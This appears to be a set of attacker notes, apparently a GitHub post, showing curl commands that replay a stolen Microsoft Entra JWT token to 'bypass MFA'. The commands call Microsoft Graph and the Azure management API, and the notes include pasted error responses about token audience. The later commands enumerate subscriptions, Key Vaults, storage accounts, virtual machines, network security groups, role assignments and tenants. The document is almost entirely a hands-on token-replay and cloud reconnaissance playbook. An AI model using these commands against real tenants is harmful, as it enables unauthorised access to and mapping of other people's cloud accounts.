`# Set the stolen token as a variable`
`export TOKEN="[Paste_Your_Full_JWT_Token_Here]"`

`# 1. Bypass MFA to read user profile (MS Graph)`
`curl -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/me"`

`# 2. Bypass MFA to list Azure Resources (ARM API)`
`# Note: This only works if the 'aud' in your token is https://management.azure.com/`
`curl -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"`


***
Error
 curl -H "Authorization: Bearer $TOKEN222" "https://graph.microsoft.com/v1.0/me"
{"error":{"code":"InvalidAuthenticationToken","message":"Access token validation failure. Invalid audience.","innerError":{"date":"2026-03-19T19:33:05","request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259","client-request-id":"ee06db6d-12fc-4a47-9e6b-a487d7dec259"}}}   


curl -H "Authorization: Bearer $TOKEN222" "https://management.azure.com/subscriptions?api-version=2020-01-01"
{"error":{"code":"InvalidAuthenticationTokenAudience","message":"The access token has been obtained for wrong audience or resource 'c44b4083-3bb0-49c1-b47d-974e53cbdf3c'. It should exactly match with one of the allowed audiences 'https://management.core.windows.net/','https://management.core.windows.net','https://management.azure.com/','https://management.azure.com'."}}   



<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
<img width="1151" height="488" alt="image" src="https://github.com/user-attachments/assets/8c724b1c-2039-4b8b-bec4-996c5d68f25f" />
curl -H "Authorization: Bearer $NEW_TOKEN" "https://management.azure.com/subscriptions?api-version=2020-01-01"    

curl -H "Authorization: Bearer $TOKEN" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/resourceGroups?api-version=2021-04-01"      


curl -H "Authorization: Bearer $TOKEN" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/resources?\$filter=resourceType%20eq%20'Microsoft.KeyVault/vaults'&api-version=2021-04-01"

  curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Storage/storageAccounts?api-version=2021-09-01"

                          
curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Compute/virtualMachines?api-version=2021-07-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Web/sites?api-version=2021-03-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/YOUR_SUBSCRIPTION_ID/providers/Microsoft.Network/networkSecurityGroups?api-version=2021-05-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.Authorization/roleAssignments?api-version=2015-07-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/subscriptions/SUBSCRIPTION_ID/providers/Microsoft.ClassicCompute/virtualMachines?api-version=2016-04-01"

curl -H "Authorization: Bearer $TOKEN222" \
"https://management.azure.com/tenants?api-version=2020-01-01"

                                                                                                                                                                                       


echo "65794A...[PASTE_FULL_HEX_STRING]" | xxd -r -p